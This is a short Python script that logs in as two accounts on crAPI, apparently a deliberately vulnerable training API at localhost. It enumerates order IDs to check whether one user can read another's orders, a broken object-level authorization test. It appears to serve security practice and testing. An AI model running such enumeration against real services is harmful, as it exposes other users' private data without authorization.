import requests

BASE="http://localhost:8888" # crAPI address

def login(email, password):
    s = requests.Session()
    r = s.post(f"{BASE}/identity/api/auth/login",
               json={"email": email, "password": password})
    r.raise_for_status()
    token = r.json()["token"]
    return s, token

userA_session, userA_token = login("email", "password") # Replace "email" and "password" with your accountA credentials
userB_session, userB_token = login("email", "password") # Replace "email" and "password" with your accountB credentials

def auth_headers(token, session):
    h = {"Authorization": f"Bearer {token}"}
    csrftoken = session.cookies.get("csrftoken")
    if csrftoken:
        h["X-CSRFToken"] = csrftoken
    return h

for order_id in range(1, 40):
    url = f"{BASE}/workshop/api/shop/orders/{order_id}"
    a = userA_session.get(url, headers=auth_headers(userA_token, userA_session))
    b = userB_session.get(url, headers=auth_headers(userB_token, userB_session))

    if b.status_code == 200 and "userA@gmail.com" in b.text:
        print(f"[BOLA] order {order_id}: userB see userA data")
    else:
        print(f"[ok]   order {order_id}: userB {b.status_code}")
